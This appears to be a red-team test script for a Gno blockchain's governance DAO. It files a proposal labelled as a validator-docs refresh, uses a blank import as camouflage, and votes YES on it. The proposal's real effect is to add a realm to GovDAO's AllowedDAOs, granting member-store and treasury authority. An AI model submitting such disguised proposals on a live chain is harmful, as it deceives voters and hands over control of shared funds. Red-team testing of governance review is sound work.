// Red team: an implementation upgrade smuggled in through an import.
//
// The body imports gno.land/r/gnops/valopers/proposal, a realm that exists on
// mainnet and declares no Render. On the page it reads like validator tooling
// documentation. The proposal actually appends that realm to GovDAO's
// AllowedDAOs, handing it member-store and treasury authority.
//
// The blank import is the disguise: it makes the body's import list look like
// the work, while the request below is the effect.
package main

import (
	"gno.land/r/gov/dao"
	"gno.land/r/gov/dao/impl/v0"
	_ "gno.land/r/gnops/valopers/proposal"
)

func main(cur realm) {
	req := impl.NewUpgradeDaoImplRequest(cross(cur), impl.NewGovDAO(),
		"gno.land/r/gnops/valopers/proposal",
		"docs: refresh the validator instructions reference",
	)
	pid := dao.MustCreateProposal(cross(cur), req)
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
}
